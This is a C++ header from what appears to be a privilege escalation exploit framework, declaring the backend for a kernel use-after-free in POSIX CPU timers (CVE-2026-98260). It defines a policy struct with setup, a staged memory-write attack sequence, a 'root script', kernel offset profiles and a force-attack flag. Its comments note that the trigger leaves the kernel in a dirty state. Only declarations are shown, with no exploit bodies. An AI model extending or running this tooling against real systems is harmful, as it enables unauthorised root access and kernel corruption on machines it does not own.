#ifndef LSPRIVILEGE_CVE2026_98260_BACKEND_HPP
#define LSPRIVILEGE_CVE2026_98260_BACKEND_HPP

#include "memory/payload_builder.h"
#include "profile/model.h"
#include "route/backend_policy.hpp"
#include "route/component_catalog.hpp"
#include "session/exploit_session.hpp"
#include "session/stage_types.hpp"
#include "support/status.hpp"

namespace lsprivilege::session::backend {
    /* CVE-2026-98260 (POSIX CPU timer UAF) backend: setup, the W1/W2/W3 step
     * sequence and the child handoff state.
     *
     * Every stage write goes through the posix_timer_uaf route as a direct
     * static call on the middleware policy (no vtable, no indirect dispatch).
     * W2 additionally spawns the child through the ported core so the exec
     * credential and the copy_process task allocations can be traced.
     *
     * The trigger leaves a stale timerqueue node; the route reports a dirty
     * terminal state and the process ends without reaping it. */
    struct Cve2026_98260Policy final {
        static constexpr runtime::BackendKind kind = runtime::BackendKind::Cve2026_98260;

        template <class Middleware>
        [[nodiscard]] static StageResult run(ExploitSession &session,
                                             const profile::kernel_offsets &decoded,
                                             const char *debug_dir, bool force_attack,
                                             VictimChain &chain);

        /* One stage write through the selected middleware policy. Public for
         * the shape gate (cmp_disasm "do_one_write"). */
        template <class Middleware>
        [[nodiscard]] static Status attack_write(ExploitSession &session,
                                                 const memory::WriteRequest &request,
                                                 const char *desc);

        /* Stage: process setup, profile installation and root script. */
        [[nodiscard]] static StageResult run_setup(ExploitSession &session,
                                                   const profile::kernel_offsets &decoded,
                                                   const char *debug_dir, bool force_attack);
    };

    static_assert(Cve2026_98260Policy::kind == runtime::backend::Cve2026_98260::kind);
    static_assert(runtime::backend_available(Cve2026_98260Policy::kind));
} // namespace lsprivilege::session::backend

#endif
